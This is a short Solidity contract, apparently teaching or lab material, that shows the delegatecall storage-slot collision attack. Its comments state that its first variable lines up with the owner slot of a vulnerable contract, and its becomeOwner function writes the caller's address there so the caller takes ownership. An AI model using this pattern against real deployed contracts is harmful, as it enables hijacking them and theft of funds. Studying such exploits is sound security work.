// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

contract DelegateCallAttack {
    // This variable occupies storage slot 0.
    // In the vulnerable contract, slot 0 is the owner.
    address public attacker;

    function becomeOwner() external {
        attacker = msg.sender;
    }
}
